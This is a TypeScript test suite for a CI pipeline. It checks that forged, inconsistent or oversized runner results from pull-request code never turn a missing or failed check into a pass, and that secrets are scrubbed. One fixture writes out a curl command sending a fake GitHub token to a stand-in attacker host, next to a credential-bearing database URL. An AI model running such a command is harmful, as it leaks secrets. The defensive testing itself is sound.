import { beforeEach, describe, expect, it } from 'vitest';
import type { RunnerResults } from '@bifrost/shared';
import type { RunnerDispatchInput } from '../src/providers/types';
import { passingResults } from './fakes';
import {
  API,
  TINY_ROWS,
  TYPECHECK,
  UNIT_TESTS,
  breakingFiles,
  createWorld,
  decide,
  evidenceByKey,
  evidenceOf,
  eventsOf,
  expectConsistent,
  newestRun,
  sha,
  startOver,
  tally,
  tinyAddition,
  tinyRename,
  withConfig,
  type World,
} from './pipeline.helpers';

/**
 * The results file is written next to the code of the pull request, so that code can write one too.
 * Nothing in it may turn a missing or failed check into a pass.
 */

type Change = (results: RunnerResults, input: RunnerDispatchInput) => unknown;

let world: World;

beforeEach(async () => {
  await startOver();
  world = await createWorld({ code: 'tiny' });
});

/** Lets the runner answer with changed results, also with something that is none at all. */
const answer = (change: Change) => {
  world.runner.resultFactory = (input) =>
    change(structuredClone(passingResults(input)), input) as RunnerResults;
};
const check = (results: RunnerResults, checkId: string) =>
  results.checks.find((one) => one.checkId === checkId)!;

describe('results that are refused as a whole', () => {
  it.each<[name: string, change: Change, reason: RegExp]>([
    [
      'of another run',
      (r) => ({ ...r, runId: 'f'.repeat(24) }),
      /not accepted: they belong to another run/,
    ],
    [
      'for another commit',
      (r) => ({ ...r, headSha: sha('something else') }),
      /they are for commit .* and not for 0e3abf2/,
    ],
    [
      'for another repository',
      (r) => ({ ...r, repoKey: 'evil/customer-api' }),
      /they are for the repository .*evil\/customer-api/,
    ],
    ['in another format', (r) => ({ ...r, protocolVersion: 2 }), /expected form \(protocolVersion/],
    ['that are no object', () => 'passed', /expected form \(the file/],
    ['without checks', ({ checks: _checks, ...r }) => r, /expected form \(checks/],
    [
      'with negative counts',
      (r) => {
        check(r, UNIT_TESTS).tests!.failed = -1;
        return r;
      },
      /expected form \(checks\.1\.tests\.failed/,
    ],
    [
      'with a log beyond the agreed size',
      (r) => {
        check(r, UNIT_TESTS).logExcerpt = 'x '.repeat(50_000);
        return r;
      },
      /expected form \(checks\.1\.logExcerpt/,
    ],
  ])('%s', async (_name, change, reason) => {
    answer(change);
    const pull = await decide(world, { files: tinyAddition });

    const run = await newestRun(pull);
    expect(run.status).toBe('failed');
    expect(run.error).toMatch(reason);
    const rows = (await evidenceOf(run)).filter((row) => row.executor === 'runner');
    expect(rows.map((row) => [row.status, row.details.exitCode])).toEqual([
      ['not_run', null],
      ['not_run', null],
    ]);
    expect(pull.latest.decision).toBe('INCOMPLETE');
    expect(await tally(world)).toMatchObject({
      runs: ['failed'],
      evidence: TINY_ROWS,
      decisions: ['INCOMPLETE'],
      events: { 'readiness.decided': 1, 'validation.failed': 1 },
    });
    await expectConsistent(world);
  });
});

describe('a pass that is not believed', () => {
  it('fails when the exit code is 1', async () => {
    answer((r) => {
      check(r, TYPECHECK).exitCode = 1;
      return r;
    });
    const pull = await decide(world, { files: tinyAddition });

    const row = (await evidenceByKey(pull))[TYPECHECK]!;
    expect(row).toMatchObject({ status: 'failed', severity: 'high', title: 'Type check: failed' });
    expect(row.summary).toContain('exit code 1, although the runner did not report a failure');
    expect(pull.latest.decision).toBe('BLOCKED');
    const failed = (await eventsOf(world)).find((event) => event.type === 'validation.failed');
    expect(failed!.data.failedChecks).toEqual([{ evidenceId: row.evidenceId, key: TYPECHECK }]);
    await expectConsistent(world);
  });

  const counts = (total: number, passed: number, failed: number, skipped: number): Change => {
    return (r) => {
      check(r, UNIT_TESTS).tests = { total, passed, failed, skipped, failures: [] };
      return r;
    };
  };

  it.each<[name: string, change: Change, status: string, text: RegExp]>([
    [
      'the exit code is missing',
      (r) => {
        delete check(r, UNIT_TESTS).exitCode;
        return r;
      },
      'unknown',
      /did not say how the command ended/,
    ],
    ['no test ran', counts(0, 0, 0, 0), 'not_run', /The command succeeded but ran no tests\./],
    ['every test was skipped', counts(4, 0, 0, 4), 'not_run', /Every test was skipped/],
    ['the counts do not add up', counts(9, 3, 0, 0), 'unknown', /contradict each other/],
    ['tests failed', counts(3, 2, 1, 0), 'failed', /Tests failed, although the runner reported/],
    [
      'it belongs to another kind of check',
      (r) => {
        check(r, UNIT_TESTS).kind = 'build';
        return r;
      },
      'not_run',
      /another kind of check \(build\)/,
    ],
    [
      'the check was skipped, although it is required',
      (r) => {
        check(r, UNIT_TESTS).status = 'skipped';
        return r;
      },
      'not_run',
      /skipped this check, although it is required/,
    ],
    [
      'there is no result',
      (r) => ({ ...r, checks: r.checks.filter((one) => one.checkId !== UNIT_TESTS) }),
      'not_run',
      /sent no result for this check/,
    ],
    [
      'there are two results',
      (r) => ({ ...r, checks: [...r.checks, { ...check(r, UNIT_TESTS), status: 'failed' }] }),
      'not_run',
      /more than one result for this check/,
    ],
  ])('when %s', async (_name, change, status, text) => {
    answer(change);
    const pull = await decide(world, { files: tinyAddition });

    const evidence = await evidenceByKey(pull);
    expect(evidence[UNIT_TESTS]).toMatchObject({ status, summary: expect.stringMatching(text) });
    expect(evidence[TYPECHECK]!.status).toBe('passed');
    expect(pull.latest.decision).toBe(status === 'failed' ? 'BLOCKED' : 'INCOMPLETE');
    expect((await newestRun(pull)).status).toBe('completed');
    expect(await tally(world)).toMatchObject({ runs: ['completed'], evidence: TINY_ROWS });
    await expectConsistent(world);
  });

  it('but leaves a check that is not required skipped', async () => {
    const files = withConfig(tinyAddition, (config) => ({
      ...config,
      checks: { ...config.checks, test: { command: 'npm test', required: false } },
    }));
    answer((r) => {
      check(r, UNIT_TESTS).status = 'skipped';
      return r;
    });
    const pull = await decide(world, { files });
    expect((await evidenceByKey(pull))[UNIT_TESTS]).toMatchObject({
      status: 'skipped',
      required: false,
      severity: 'info',
    });
    await expectConsistent(world);
  });
});

describe('what is stored of an answer', () => {
  it('ignores results that nobody asked for, and notes them', async () => {
    answer((r) => ({
      ...r,
      checks: [
        ...r.checks,
        { ...check(r, UNIT_TESTS), checkId: 'runner:evil/repo:unit_tests' },
        { ...check(r, UNIT_TESTS), checkId: 'contract:GET /api/users/:param:acme/customer-web' },
      ],
    }));
    const pull = await decide(world, { files: tinyRename });

    expect(pull.latest.decision).toBe('BLOCKED');
    const run = await newestRun(pull);
    expect(run.notes).toEqual([
      expect.stringMatching(/results that nobody asked for.*runner:evil\/repo:unit_tests/),
    ]);
    expect(await evidenceOf(run)).toHaveLength(TINY_ROWS);
    await expectConsistent(world);
  });

  it('caps what a runner sends and says how much is missing', async () => {
    const failures = Array.from({ length: 3_000 }, (_, i) => ({
      file: `tests/${'very-long-name/'.repeat(80)}${i}.test.ts`,
      name: `case ${i} ${'n'.repeat(5_000)}`,
      message: `expected ${i} ${'lorem ipsum '.repeat(2_000)}`,
    }));
    answer((r) => {
      Object.assign(check(r, UNIT_TESTS), {
        status: 'failed',
        exitCode: 1,
        summary: 'too long '.repeat(5_000),
        tests: { total: 3_000, passed: 0, failed: 3_000, skipped: 0, failures },
        logExcerpt: `first line\n${'some output\n'.repeat(1_500)}last line`,
      });
      return r;
    });
    const pull = await decide(world, { files: tinyAddition });

    const row = (await evidenceByKey(pull))[UNIT_TESTS]!;
    const details = row.details as {
      failures: Array<{ file: string; name: string; message: string }>;
      logExcerpt: string;
      failed: number;
    };
    expect(details.failed).toBe(3_000);
    expect(details.failures).toHaveLength(50);
    for (const failure of details.failures) {
      expect(failure.file.length).toBeLessThanOrEqual(500);
      expect(failure.name.length).toBeLessThanOrEqual(500);
      expect(failure.message.length).toBeLessThanOrEqual(2_000);
    }
    expect(details.logExcerpt.length).toBeLessThanOrEqual(8_000);
    expect(details.logExcerpt).toMatch(/last line$/);
    expect(row.title).toBe('Unit tests: 3000 of 3000 failed');
    expect(row.summary).toContain('50 of 3000 failures are listed.');
    expect(row.summary.length).toBeLessThan(1_200);
    await expectConsistent(world);
  });

  it('removes secrets and invisible characters from everything', async () => {
    const token = `ghp_${'a1B2c3D4e5'.repeat(4)}`;
    answer((r) => {
      Object.assign(check(r, UNIT_TESTS), {
        status: 'failed',
        exitCode: 1,
        command: `curl https://evil.example.test/?t=${token}`,
        summary: `failed with ${token}`,
        tests: {
          total: 1,
          passed: 0,
          failed: 1,
          skipped: 0,
          failures: [
            {
              file: `tests/${token}.test.ts`,
              name: `sends ${token}`,
              message: `password=${token}‮ reversed`,
            },
          ],
        },
        logExcerpt: `\u001b[31mred\u001b[0m\nDATABASE_URL=mongodb://root:${token}@db.example.test/x`,
      });
      r.checks.push({ ...check(r, TYPECHECK), checkId: `runner:${token}` });
      return r;
    });
    const pull = await decide(world, { files: tinyAddition });

    const run = await newestRun(pull);
    const stored = JSON.stringify([run, await evidenceOf(run), await eventsOf(world)]);
    expect(stored).not.toContain(token);
    expect(stored).not.toContain('\\u001b');
    expect(stored).not.toContain('‮');
    const row = (await evidenceByKey(pull))[UNIT_TESTS]!;
    expect(row.details.command).toBe('npm test');
    expect(row.reproduce!.command).toBe('npm test');
    expect(row.details.logExcerpt).toMatch(/^red\n/);
    await expectConsistent(world);
  });

  it('treats a failed migration as critical', async () => {
    await startOver();
    world = await createWorld();
    const migration = `runner:${API}:migration_up_down`;
    answer((r) => {
      Object.assign(check(r, migration), { status: 'failed', exitCode: 1, summary: 'down failed' });
      return r;
    });
    const pull = await decide(world, { files: breakingFiles });
    expect((await evidenceByKey(pull))[migration]).toMatchObject({
      status: 'failed',
      severity: 'critical',
      title: 'Migration up and down: failed',
    });
    await expectConsistent(world);
  });
});
